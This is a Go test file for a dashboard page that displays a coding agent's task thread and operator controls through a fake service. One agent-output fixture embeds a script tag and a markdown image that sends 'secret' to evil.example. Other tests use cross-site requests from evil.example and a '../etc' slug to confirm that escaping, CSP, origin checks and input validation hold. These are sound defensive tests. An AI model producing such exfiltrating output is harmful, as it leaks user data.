package main

// C3a, the coding page (docs/coding-agent.md, "The coding page"): a
// coding task's thread, its live run, and the operator's actions, all
// through scheff-coder's API with the dashboard's token. Actions swap
// the task in place; a refusal lands next to the control that was used.

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/scheff-of-staff/scheff-of-staff/spa/coder"
)

// fakeCoder plays scheff-coder: one Detail per slug, simple state
// changes on the actions, and a record of every call.
type fakeCoder struct {
	mu      sync.Mutex
	tasks   map[string]*coder.Detail
	calls   []string
	bodies  []map[string]any
	refuse  int
	reason  string
	newSlug string
}

func (f *fakeCoder) handler(w http.ResponseWriter, r *http.Request) {
	f.mu.Lock()
	defer f.mu.Unlock()
	w.Header().Set("Content-Type", "application/json")
	if r.Header.Get("X-Coder-Token") != "dash-tok" {
		w.WriteHeader(401)
		return
	}
	if r.Method == http.MethodGet {
		if r.URL.Path == "/tasks" {
			_ = json.NewEncoder(w).Encode(map[string]any{"tasks": []any{}})
			return
		}
		d, ok := f.tasks[strings.TrimPrefix(r.URL.Path, "/tasks/")]
		if !ok {
			w.WriteHeader(404)
			_, _ = w.Write([]byte(`{"error":"coding project not found"}`))
			return
		}
		_ = json.NewEncoder(w).Encode(d)
		return
	}
	var body map[string]any
	_ = json.NewDecoder(r.Body).Decode(&body)
	slug, _ := body["slug"].(string)
	f.calls = append(f.calls, r.URL.Path+" "+slug)
	f.bodies = append(f.bodies, body)
	if f.refuse != 0 {
		w.WriteHeader(f.refuse)
		_ = json.NewEncoder(w).Encode(map[string]string{"error": f.reason})
		return
	}
	d := f.tasks[slug]
	switch r.URL.Path {
	case "/propose":
		_ = json.NewEncoder(w).Encode(map[string]string{"slug": f.newSlug})
		return
	case "/approve", "/reply":
		d.Task.CodingStatus, d.Task.YourTurn, d.YourTurn = "approved", false, false
		if msg, ok := body["message"].(string); ok {
			d.Thread = append(d.Thread, coder.Entry{At: "2026-12-09T12:00:00Z", Who: "operator", Text: msg})
		}
	case "/close":
		d.Task.CodingStatus, d.Task.YourTurn, d.YourTurn = "done", false, false
	case "/request":
		d.Request, _ = body["prompt"].(string)
	}
	_, _ = w.Write([]byte(`{}`))
}

func (f *fakeCoder) called() []string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return append([]string(nil), f.calls...)
}

func reviewTask() *coder.Detail {
	return &coder.Detail{
		Task: coder.Task{Slug: "hub-tidy", Title: "Hub: tidy the help", CodingStatus: "review", Repo: "scheff-of-staff/scheff-of-staff",
			Base: "main", Branch: "coder/hub-tidy", SpendUSD: 1.7, ThreadBudgetUSD: 20, Runs: 2, PRNumber: "99",
			PRURL: "https://github.com/scheff-of-staff/scheff-of-staff/pull/99", YourTurn: true, YourTurnSince: "2026-12-09T11:40:00Z"},
		Request: "Tidy the Makefile help text, keeping every target.", YourTurn: true,
		Thread: []coder.Entry{
			{At: "2026-12-09T09:00:00Z", Who: "operator", Brief: true, Text: "Tidy the Makefile help text, keeping every target."},
			{At: "2026-12-09T09:06:00Z", Who: "agent", RunID: "r1", Outcome: "question", Meta: "1 commits · 2 files · 1 checks passed · $1.0700 · 46 turns",
				Text: "I found two ways.\n\n## Questions\n\n1. **Keep** the old name?"},
			{At: "2026-12-09T11:30:00Z", Who: "operator", Text: "Keep the old name."},
			{At: "2026-12-09T11:40:00Z", Who: "agent", RunID: "r2", Outcome: "done", Meta: "2 commits · 3 files · 1 checks passed · $0.6300 · 23 turns",
				Text: "Done. <script>alert(1)</script> ![pixel](https://evil.example/p.png?d=secret)"},
		},
	}
}

func workingTask() *coder.Detail {
	return &coder.Detail{
		Task:    coder.Task{Slug: "busy", Title: "Reader: tests", CodingStatus: "working", Repo: "scheff-of-staff/scheff-reader", Base: "main", SpendUSD: 0.2, ThreadBudgetUSD: 20, Runs: 0},
		Request: "Add tests for the store, please.",
		Thread:  []coder.Entry{},
		Live:    &coder.Live{State: "working", ElapsedMs: 125000, Turns: 7, ToolCalls: 12, Tools: map[string]int{"Edit": 3, "Bash": 9}, Denied: 1},
	}
}

func proposedTask() *coder.Detail {
	return &coder.Detail{
		Task:    coder.Task{Slug: "fresh", Title: "Reader: Undo", CodingStatus: "proposed", Repo: "scheff-of-staff/scheff-reader", Base: "main", BudgetUSD: 5, ThreadBudgetUSD: 20},
		Request: "Add an Undo affordance after a card is collapsed.", YourTurn: false, Thread: []coder.Entry{},
	}
}

const codingVaultFile = "---\ntype: project\nkind: coding\ncoding_status: %s\ntitle: \"%s\"\nstatus: active\n---\n\n# %s\n\n## Request\n\nThe vault's copy of the brief.\n\n## Log\n"

// codingServer is the dashboard over a vault holding the three coding
// tasks and an ordinary project, talking to a fake scheff-coder (or to
// coderURL when given, e.g. one that doesn't answer).
func codingServer(t *testing.T, coderURL string) (*httptest.Server, *fakeCoder) {
	t.Helper()
	return codingServerRepos(t, coderURL, []string{"scheff-of-staff/scheff-reader", "scheff-of-staff/scheff-of-staff"})
}

// codingServerRepos is codingServer with the allowlist the deploy
// rendered into SCHEFF_CODER_REPOS.
func codingServerRepos(t *testing.T, coderURL string, repos []string) (*httptest.Server, *fakeCoder) {
	t.Helper()
	root := t.TempDir()
	proj := filepath.Join(root, "04_Projects")
	if err := os.MkdirAll(proj, 0o755); err != nil {
		t.Fatal(err)
	}
	f := &fakeCoder{tasks: map[string]*coder.Detail{"hub-tidy": reviewTask(), "busy": workingTask(), "fresh": proposedTask()}, newSlug: "reader-tests"}
	for slug, d := range f.tasks {
		body := fmt.Sprintf(codingVaultFile, d.Task.CodingStatus, d.Task.Title, d.Task.Title)
		if err := os.WriteFile(filepath.Join(proj, slug+".md"), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(proj, "my-piece.md"), []byte(projectFixture), 0o644); err != nil {
		t.Fatal(err)
	}
	cs := httptest.NewServer(http.HandlerFunc(f.handler))
	t.Cleanup(cs.Close)
	if coderURL == "" {
		coderURL = cs.URL
	}
	a := newApp(root, "http://127.0.0.1:1", "", "", "", "", "", "", "", "http://127.0.0.1:1", "", "openai-embed", "http://127.0.0.1:1")
	a.coder = coder.New(coderURL, "dash-tok")
	a.coderRepos = repos
	srv := httptest.NewServer(a.routes())
	t.Cleanup(srv.Close)
	return srv, f
}

func mustContain(t *testing.T, body string, wants ...string) {
	t.Helper()
	for _, w := range wants {
		if !strings.Contains(body, w) {
			t.Errorf("missing %q", w)
		}
	}
	if t.Failed() {
		t.Logf("body:\n%s", body)
	}
}

func TestCodingPage_ShowsTheThreadOnTheOperatorsTurn(t *testing.T) {
	srv, _ := codingServer(t, "")
	resp, body := getBody(t, http.DefaultClient, srv.URL+"/project?slug=hub-tidy")
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	mustContain(t, body,
		`id="coding-task"`, "Hub: tidy the help", "your turn",
		"scheff-of-staff/scheff-of-staff", "main", "$1.70 of $20",
		`href="https://github.com/scheff-of-staff/scheff-of-staff/pull/99"`,
		"Tidy the Makefile help text, keeping every target.",
		"run 1", "question", "<strong>Keep</strong>", "1 commits · 2 files",
		"run 2", "Keep the old name.",
		"model output",
		`hx-post="/api/coding/reply"`, `name="message"`, `name="thread_budget_usd"`,
		`hx-post="/api/coding/close"`, `class="coding-result"`,
		"/static/site.css")
	if strings.Contains(body, "/api/rename-project") || strings.Contains(body, "/article?slug=hub-tidy") {
		t.Error("the coding page offers rename or the writer")
	}
	if strings.Contains(body, `hx-post="/api/coding/approve"`) || strings.Contains(body, `hx-post="/api/coding/stop"`) {
		t.Error("Approve or Stop offered on the operator's turn")
	}
}

func TestCodingPage_ModelOutputCannotRunOrLoadAnything(t *testing.T) {
	srv, _ := codingServer(t, "")
	resp, body := getBody(t, http.DefaultClient, srv.URL+"/project?slug=hub-tidy")
	if strings.Contains(body, "<script>alert") {
		t.Error("model output ran as HTML")
	}
	csp := resp.Header.Get("Content-Security-Policy")
	if !strings.Contains(csp, "img-src 'self'") || !strings.Contains(csp, "script-src 'self'") {
		t.Errorf("Content-Security-Policy = %q: an image in an answer could carry repository content out", csp)
	}
}

func TestCodingPage_WhileARunWorksItPollsTheLiveNumbers(t *testing.T) {
	srv, _ := codingServer(t, "")
	_, body := getBody(t, http.DefaultClient, srv.URL+"/project?slug=busy")
	mustContain(t, body, `hx-get="/coding/live?slug=busy"`, `hx-trigger="every`, "working", "7 turns", "12 tool calls", "1 refused", "2m05s",
		`hx-post="/api/coding/stop"`, "Add tests for the store, please.")
	if strings.Contains(body, `hx-post="/api/coding/reply"`) {
		t.Error("a reply box while the run works")
	}
}

func TestCodingPage_ProposedOffersApproveAndAnEditableBrief(t *testing.T) {
	srv, _ := codingServer(t, "")
	_, body := getBody(t, http.DefaultClient, srv.URL+"/project?slug=fresh")
	mustContain(t, body, `hx-post="/api/coding/approve"`, `hx-confirm=`, `hx-post="/api/coding/request"`, `name="prompt"`,
		"Add an Undo affordance after a card is collapsed.", `hx-post="/api/coding/close"`)
}

func TestCodingPage_WhenTheServiceDoesNotAnswerShowsTheVaultCopy(t *testing.T) {
	srv, _ := codingServer(t, "http://127.0.0.1:1")
	resp, body := getBody(t, http.DefaultClient, srv.URL+"/project?slug=hub-tidy")
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	mustContain(t, body, "The coding service isn&#39;t answering", "The vault's copy of the brief.", "Hub: tidy the help")
	if strings.Contains(body, `hx-post="/api/coding/reply"`) {
		t.Error("actions offered without the service")
	}
}

func TestLive_KeepsPollingWhileRunningAndSwapsTheTaskWhenDone(t *testing.T) {
	srv, f := codingServer(t, "")
	resp, body := getBody(t, http.DefaultClient, srv.URL+"/coding/live?slug=busy")
	if resp.Header.Get("HX-Retarget") != "" {
		t.Fatal("a running task retargeted")
	}
	mustContain(t, body, `id="coding-live"`, `hx-trigger="every`, "7 turns")
	f.mu.Lock()
	f.tasks["busy"].Task.CodingStatus, f.tasks["busy"].YourTurn, f.tasks["busy"].Live = "review", true, nil
	f.tasks["busy"].Thread = []coder.Entry{{At: "2026-12-09T09:00:00Z", Who: "agent", RunID: "r1", Outcome: "done", Text: "All six tests pass."}}
	f.mu.Unlock()
	resp, body = getBody(t, http.DefaultClient, srv.URL+"/coding/live?slug=busy")
	if resp.Header.Get("HX-Retarget") != "#coding-task" || resp.Header.Get("HX-Reswap") != "outerHTML" {
		t.Fatalf("retarget %q %q", resp.Header.Get("HX-Retarget"), resp.Header.Get("HX-Reswap"))
	}
	mustContain(t, body, `id="coding-task"`, "All six tests pass.", `hx-post="/api/coding/reply"`)
	assertNoReload(t, body)
	if strings.Contains(body, `hx-trigger="every`) {
		t.Error("the finished task still polls")
	}
}

func TestReply_SendsTheMessageAndSwapsTheTask(t *testing.T) {
	srv, f := codingServer(t, "")
	resp, body := htmxPost(t, srv.URL+"/api/coding/reply", url.Values{"slug": {"hub-tidy"}, "message": {"  Now add a test.  "}, "thread_budget_usd": {"35"}})
	if resp.StatusCode != 200 || resp.Header.Get("HX-Retarget") != "" {
		t.Fatalf("status %d retarget %q:\n%s", resp.StatusCode, resp.Header.Get("HX-Retarget"), body)
	}
	if c := f.called(); len(c) != 1 || c[0] != "/reply hub-tidy" {
		t.Fatalf("calls %v", c)
	}
	if f.bodies[0]["message"] != "Now add a test." || f.bodies[0]["thread_budget_usd"] != 35.0 {
		t.Fatalf("sent %v", f.bodies[0])
	}
	mustContain(t, body, `id="coding-task"`, "Now add a test.", "queued")
	assertNoReload(t, body)
}

func TestReply_RefusalsLandNextToTheButton(t *testing.T) {
	srv, f := codingServer(t, "")
	resp, body := htmxPost(t, srv.URL+"/api/coding/reply", url.Values{"slug": {"hub-tidy"}, "message": {"   "}})
	if resp.Header.Get("HX-Retarget") != "next .coding-result" || !strings.Contains(body, "form-result err") || len(f.called()) != 0 {
		t.Fatalf("empty message: %q %s %v", resp.Header.Get("HX-Retarget"), body, f.called())
	}
	_, body = htmxPost(t, srv.URL+"/api/coding/reply", url.Values{"slug": {"hub-tidy"}, "message": {"Go on."}, "thread_budget_usd": {"lots"}})
	if !strings.Contains(body, "form-result err") || len(f.called()) != 0 {
		t.Fatalf("bad budget: %s %v", body, f.called())
	}
	f.refuse, f.reason = 409, "project is working; a reply waits for the operator's turn"
	resp, body = htmxPost(t, srv.URL+"/api/coding/reply", url.Values{"slug": {"hub-tidy"}, "message": {"Go on."}})
	if resp.Header.Get("HX-Retarget") != "next .coding-result" || !strings.Contains(body, "a reply waits for the operator&#39;s turn") {
		t.Fatalf("409: %q %s", resp.Header.Get("HX-Retarget"), body)
	}
	_, body = htmxPost(t, srv.URL+"/api/coding/reply", url.Values{"slug": {"../etc"}, "message": {"Go on."}})
	if !strings.Contains(body, "form-result err") {
		t.Fatalf("bad slug: %s", body)
	}
}

func TestActions_ApproveStopCloseAndTheBrief(t *testing.T) {
	srv, f := codingServer(t, "")
	for _, x := range []struct {
		path string
		form url.Values
		call string
		want string
	}{
		{"/api/coding/request", url.Values{"slug": {"fresh"}, "prompt": {"Add Undo after a collapse, with a test."}}, "/request fresh", "Add Undo after a collapse, with a test."},
		{"/api/coding/approve", url.Values{"slug": {"fresh"}}, "/approve fresh", "queued"},
		{"/api/coding/stop", url.Values{"slug": {"busy"}}, "/stop busy", "Stopping"},
		{"/api/coding/close", url.Values{"slug": {"hub-tidy"}}, "/close hub-tidy", "closed"},
	} {
		resp, body := htmxPost(t, srv.URL+x.path, x.form)
		c := f.called()
		if resp.StatusCode != 200 || len(c) == 0 || c[len(c)-1] != x.call {
			t.Fatalf("%s: %d %v", x.path, resp.StatusCode, c)
		}
		if !strings.Contains(body, `id="coding-task"`) || !strings.Contains(body, x.want) {
			t.Errorf("%s: missing %q:\n%s", x.path, x.want, body)
		}
		assertNoReload(t, body)
	}
}

func TestApprove_SavesAnEditedBriefFirst(t *testing.T) {
	srv, f := codingServer(t, "")
	was := "Add an Undo affordance after a card is collapsed."
	htmxPost(t, srv.URL+"/api/coding/approve", url.Values{"slug": {"fresh"}, "prompt": {was}, "prompt_was": {was}})
	if c := f.called(); strings.Join(c, ",") != "/approve fresh" {
		t.Fatalf("an unchanged brief: %v", c)
	}
	srv, f = codingServer(t, "")
	_, body := htmxPost(t, srv.URL+"/api/coding/approve", url.Values{"slug": {"fresh"}, "prompt": {"Add Undo, and a test for it, please."}, "prompt_was": {was}})
	if c := f.called(); strings.Join(c, ",") != "/request fresh,/approve fresh" {
		t.Fatalf("an edited brief: %v", c)
	}
	mustContain(t, body, `id="coding-task"`, "queued")
	srv, f = codingServer(t, "")
	_, body = htmxPost(t, srv.URL+"/api/coding/approve", url.Values{"slug": {"fresh"}, "prompt": {"Too short."}, "prompt_was": {was}})
	if len(f.called()) != 0 || !strings.Contains(body, "form-result err") {
		t.Fatalf("a bad edit: %v %s", f.called(), body)
	}
}

func TestCodingActions_RefuseCrossSiteRequests(t *testing.T) {
	srv, f := codingServer(t, "")
	for _, path := range []string{"/api/coding/reply", "/api/coding/approve", "/api/coding/stop", "/api/coding/close", "/api/coding/request", "/api/coding/propose"} {
		req, _ := http.NewRequest(http.MethodPost, srv.URL+path, strings.NewReader(url.Values{"slug": {"hub-tidy"}, "message": {"Delete everything."}}.Encode()))
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req.Header.Set("Sec-Fetch-Site", "cross-site")
		req.Header.Set("Origin", "https://evil.example")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Errorf("%s from another site: %d", path, resp.StatusCode)
		}
	}
	if c := f.called(); len(c) != 0 {
		t.Fatalf("a cross-site request reached the coding service: %v", c)
	}
	// The page's own requests still go through.
	req, _ := http.NewRequest(http.MethodPost, srv.URL+"/api/coding/close", strings.NewReader("slug=hub-tidy"))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Sec-Fetch-Site", "same-origin")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 || len(f.called()) != 1 {
		t.Fatalf("same-origin close: %d %v", resp.StatusCode, f.called())
	}
}

func TestPropose_TheNewCodingTaskForm(t *testing.T) {
	srv, f := codingServer(t, "")
	body := pageBody(t, srv.URL+"/projects")
	mustContain(t, body, `hx-post="/api/coding/propose"`, `<select name="repo"`, `value="scheff-of-staff/scheff-reader"`,
		`name="prompt"`, `name="budget_usd"`, `name="thread_budget_usd"`, `name="time_limit_min"`)

	resp, body := htmxPost(t, srv.URL+"/api/coding/propose", url.Values{"title": {"Reader: tests"}, "repo": {"scheff-of-staff/scheff-reader"},
		"base": {""}, "prompt": {"Add tests for the store, please."}, "budget_usd": {"4"}, "thread_budget_usd": {""}, "time_limit_min": {"45"}})
	if resp.Header.Get("HX-Trigger") != "projects-changed" {
		t.Errorf("HX-Trigger = %q", resp.Header.Get("HX-Trigger"))
	}
	mustContain(t, body, "form-result ok", `href="/project?slug=reader-tests"`, "Reader: tests")
	got, _ := json.Marshal(f.bodies[0])
	if string(got) != `{"budget_usd":4,"prompt":"Add tests for the store, please.","repo":"scheff-of-staff/scheff-reader","time_limit_min":45,"title":"Reader: tests"}` {
		t.Fatalf("sent %s", got)
	}
	for name, form := range map[string]url.Values{
		"no title":    {"title": {""}, "repo": {"scheff-of-staff/scheff-reader"}, "prompt": {"Add tests for the store, please."}},
		"short brief": {"title": {"T"}, "repo": {"scheff-of-staff/scheff-reader"}, "prompt": {"Tests."}},
		"bad budget":  {"title": {"T"}, "repo": {"scheff-of-staff/scheff-reader"}, "prompt": {"Add tests for the store, please."}, "budget_usd": {"-1"}},
		"bad repo":    {"title": {"T"}, "repo": {"not a repo"}, "prompt": {"Add tests for the store, please."}},
	} {
		_, body := htmxPost(t, srv.URL+"/api/coding/propose", form)
		if !strings.Contains(body, "form-result err") {
			t.Errorf("%s: %s", name, body)
		}
	}
	if len(f.called()) != 1 {
		t.Fatalf("invalid forms reached the service: %v", f.called())
	}
	f.refuse, f.reason = 400, `repository "x/y" is not in the allowlist`
	_, body = htmxPost(t, srv.URL+"/api/coding/propose", url.Values{"title": {"T"}, "repo": {"x/y"}, "prompt": {"Add tests for the store, please."}})
	mustContain(t, body, "form-result err", "not in the allowlist")
}

func TestPropose_AnEmptyAllowlistOffersNoForm(t *testing.T) {
	// The deploy renders the allowlist's names; none means the coder has
	// nothing it may work on, so the page says so instead of a form (and
	// never a free-text box that invites a repository it would refuse).
	srv, f := codingServerRepos(t, "", nil)
	body := pageBody(t, srv.URL+"/projects")
	mustContain(t, body, `<p class="new-kind-one">Coding task</p>`, "No repositories on the coding allowlist yet")
	for _, unwanted := range []string{`hx-post="/api/coding/propose"`, `name="repo"`} {
		if strings.Contains(body, unwanted) {
			t.Errorf("an empty allowlist still renders %s", unwanted)
		}
	}
	_, body = htmxPost(t, srv.URL+"/api/coding/propose", url.Values{"title": {"T"}, "repo": {"x/y"}, "prompt": {"Add tests for the store, please."}})
	mustContain(t, body, "form-result err", "No repositories on the coding allowlist yet")
	if len(f.called()) != 0 {
		t.Fatalf("a proposal reached the service with no allowlist: %v", f.called())
	}
}

func TestDashboard_CodingTasksOnTheOperatorsTurn(t *testing.T) {
	srv, _ := codingServer(t, "")
	body := pageBody(t, srv.URL+"/")
	// hub-tidy (review) and fresh (proposed) wait on the operator; busy works.
	mustContain(t, body, "2 coding tasks are your turn", `href="/project?slug=hub-tidy"`, `href="/project?slug=fresh"`)
	if strings.Contains(body, `href="/project?slug=busy"`) {
		t.Error("a working task listed as your turn")
	}
}

func TestCodingOff_NoFormAndThePlainProjectPage(t *testing.T) {
	base, _, _ := withCodingProject(t, testWriterURL)
	body := pageBody(t, base+"/projects")
	if strings.Contains(body, "/api/coding/propose") {
		t.Error("the New coding task form without the coding service")
	}
	_, body = htmxPost(t, base+"/api/coding/close", url.Values{"slug": {"reader-undo"}})
	if !strings.Contains(body, "form-result err") || !strings.Contains(body, "CODER_DASHBOARD_TOKEN") {
		t.Errorf("an action without the service: %s", body)
	}
}
